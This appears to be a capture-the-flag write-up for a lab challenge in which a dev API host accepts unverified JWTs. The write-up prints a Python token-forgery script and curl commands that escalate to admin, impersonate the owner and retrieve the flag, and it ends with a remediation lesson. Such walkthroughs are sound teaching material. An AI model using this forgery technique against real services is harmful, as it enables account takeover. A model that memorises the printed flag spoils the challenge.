- **Category:** Web / API — broken authentication (JWT verify-none on a dev host)
- **Entry point:** `http://theylietoyou.tcc/story-line` (issued account: `newWarrior / chAng3melaTer123`)
- **Root cause:** The development virtual host of the API decodes JWTs without verifying the HMAC signature. Rewriting the `role` claim to `ADMIN` turns the issued author token into the site owner's token, and the owner-only endpoint then hands over the flag.
- **Skills:** Following the Chapter 1 hint, virtual-host pivoting, JWT forgery, admin endpoint enumeration

```
F L A G — C H A P T E R 2
```

<p class="flag"><span>Flag</span><code>FLAG{nJd3-nn70-B55u-ld34}</code></p>

## The brief

The same disinformation site from Chapter 1, `theylietoyou.tcc`, is publishing hoaxes against the NREN. This chapter is about the owner of the operation — the admin account behind the site — and the flag lives behind owner-level access.

Chapter 1 left the exact thread to pull. The public OpenAPI document leaked a second hostname and a telling sentence in the `TokenResponse` description:

```
$ curl -s http://api.theylietoyou.tcc/v3/api-docs \
    | jq -r '.components.schemas.TokenResponse.description'
JWT access token returned after successful authentication.
This JWT is also very important for our DEV environment
  (untraceable-dev.theylietoyou.tcc)!
```

"This JWT is also very important for our DEV environment." That is the whole idea of this chapter.

## Step 0 — Network and account

`.tcc` resolves only over the event VPN, raised inside a container as in the other chapters. The issued account comes from the `/story-line` page bundle (the SPA is client-side, so the credentials live in the JavaScript, not the HTML):

```
$ curl -s http://theylietoyou.tcc/assets/index-ubZeohZh.js \
    | grep -oE 'Username: [^"]+|Password: [^"]+'
Username: newWarrior
Password: chAng3melaTer123
```

Logging in returns a normal JWT whose payload says the role plainly:

```
$ curl -s -X POST http://api.theylietoyou.tcc/api/auth/login \
    -H 'Content-Type: application/json' \
    -d '{"username":"newWarrior","password":"chAng3melaTer123"}'
{"accessToken":"eyJhbGciOiJIUzI1NiJ9...","tokenType":"Bearer","expiresIn":900}
# payload: { "sub":"36", "role":"AUTHOR", ... }
```

## Step 1 — AUTHOR cannot reach the owner's data

With the real token, the admin routes are all refused. The token is accepted, the role simply is not high enough:

```
/api/profile        200
/api/admin/users    403
/api/admin/flag     403    <- the owner's flag is here
POST /api/admin/impersonate/{id}  403   "Get JWT tokens as any user (admin only)"
```

The one claim standing in the way is `role`. On production this claim is protected by the HMAC signature, so I cannot just rewrite it. Production rejects any tampered token with 401. But the Chapter 1 hint pointed somewhere else.

## Step 2 — The dev host does not verify the signature

`untraceable-dev.theylietoyou.tcc` is a CNAME to the same address — an nginx virtual host, a separate build of the same API at `untraceable-dev-api.theylietoyou.tcc`. It runs the same code but, critically, it decodes the JWT and trusts its claims without checking that they are authentic. I rewrite `role` from `AUTHOR` to `ADMIN`, leave the original signature bytes in place (now invalid), and compare the two hosts:

```
Token variant                     api (prod)   untraceable-dev-api (dev)
original, role AUTHOR                 403            403
role ADMIN, original signature        401            200   <--
role ADMIN, alg=none                  401            200
role ADMIN, signed with "secret"      401            200
```

Production rejects every forged token. Dev accepts them. It reads the claims and acts on them, signature or not. The forge itself is three lines:

```
FORGED=$(python3 - "$TOK" <<'PY'
import base64,json,sys
b=lambda x: base64.urlsafe_b64encode(x).rstrip(b"=").decode()
h,p,s=sys.argv[1].split(".")
pl=json.loads(base64.urlsafe_b64decode(p+"="*(-len(p)%4))); pl["role"]="ADMIN"
print(f"{h}.{b(json.dumps(pl,separators=(',',':')).encode())}.{s}")
PY
)
```

## Step 3 — Become the owner, read the flag

With the forged ADMIN token, the owner-only endpoints open up. The users list confirms user id 1 is the site owner, `admin` (role ADMIN), and the dedicated flag endpoint returns the chapter flag:

```
$ D=http://untraceable-dev-api.theylietoyou.tcc
$ curl -s -H "Authorization: Bearer $FORGED" $D/api/admin/users | head -c 80
[{"id":1,"userId":1,"username":"admin","role":"ADMIN", ...
$ curl -s -H "Authorization: Bearer $FORGED" $D/api/admin/flag
{"flag":"FLAG{nJd3-nn70-B55u-ld34}"}
```

The impersonation endpoint — "Get JWT tokens as any user" — also becomes reachable, so I can mint a genuine token as user 1 (the owner) directly:

```
$ curl -s -X POST -H "Authorization: Bearer $FORGED" $D/api/admin/impersonate/1
{"accessToken":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIiwicm9sZSI6IkFETUlOIiwidXNlcm5hbWUiOiJhZG1pbiI.
..","tokenType":"Bearer"}
                                   F L A G — C H A P T E R 2
```

<p class="flag"><span>Flag</span><code>FLAG{nJd3-nn70-B55u-ld34}</code></p>

## Why this works — and the lesson

A dev instance was given production's data but not production's security. The dev API is on the same nginx, the same DNS, and serves the same records, but it fails open on signature verification. "Untraceable dev" was treated as a relaxed playground, yet it is one request away for anyone on the VPN.

Authorisation was delegated to a claim inside the token. The role travels in the JWT instead of being looked up from the subject at request time. The instant signature verification fails open, every role check in the application fails with it. Deriving the role server-side from `sub` would have contained this to a pure authentication bug.

The Chapter 1 hint was the key. "This JWT is also very important for our DEV environment" told you, in Chapter 1's own leaked documentation, exactly where to replay and tamper with the token.

This same forged-ADMIN primitive is the foundation of the next chapter, Count with Me, which extends it from "read the owner's flag" to computing the hidden metadata ids of any user.
